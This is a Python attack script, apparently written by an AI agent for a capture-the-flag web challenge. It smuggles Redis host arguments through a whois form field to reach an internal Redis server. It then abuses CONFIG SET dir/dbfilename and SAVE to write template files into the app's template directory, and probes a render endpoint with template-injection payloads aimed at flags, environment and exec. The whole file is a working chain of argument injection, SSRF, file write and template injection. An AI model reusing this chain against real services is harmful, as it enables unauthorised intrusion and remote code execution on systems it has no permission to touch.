#!/usr/bin/env python3
import re
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "template_probe"
OUT.mkdir(exist_ok=True)

def api(domain):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-template-probe"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd):
    return api(f"-h 127.0.0.1 -p 6379 {cmd}")

def render(name):
    try:
        with urllib.request.urlopen(BASE + "/render?" + urllib.parse.urlencode({"tpl": name}), timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

payloads = {
    "tdot": "{{.}}",
    "tnum": "{{7}}",
    "tbad": "{{nosuchfunc}}",
    "tflag": "{{flag}}",
    "texec": "{{exec}}",
    "tenv": "{{env}}",
    "tprintf": "{{printf}}",
}

log = []
redis("CONFIG SET dir /app/tpl")
for name, payload in payloads.items():
    redis(f"CONFIG SET dbfilename {name}.tpl")
    # Flush old probe keys to reduce RDB noise, but keep app cache harmless if deletion is unavailable.
    st, out = redis(f"SET {name} {payload}")
    log.append(f"### SET {name} {payload}\n{st}\n{out}\n")
    st, out = redis("SAVE")
    log.append(f"### SAVE {name}\n{st}\n{out}\n")
    st, body = render(name)
    (OUT / f"{name}.body").write_text(body, errors="replace")
    hits = "\n".join(line for line in body.splitlines() if "{{" in line or "function" in line.lower() or "error" in line.lower() or "NHNC{" in line or payload.strip("{}") in line)
    log.append(f"### render {name}\nstatus={st}\npreview={body[:1500]}\ninteresting={hits[:1500]}\n")

(OUT / "summary.txt").write_text("\n".join(log), errors="replace")
print((OUT / "summary.txt").read_text())
